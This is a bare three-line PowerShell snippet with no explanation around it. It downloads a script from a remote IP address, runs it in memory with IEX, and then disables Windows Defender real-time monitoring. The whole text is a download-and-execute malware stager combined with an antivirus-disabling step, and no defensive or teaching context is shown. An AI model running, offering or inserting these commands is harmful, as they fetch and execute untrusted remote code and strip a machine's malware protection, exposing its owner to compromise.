$c = (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')
IEX $c
Set-MpPreference -DisableRealtimeMonitoring $true
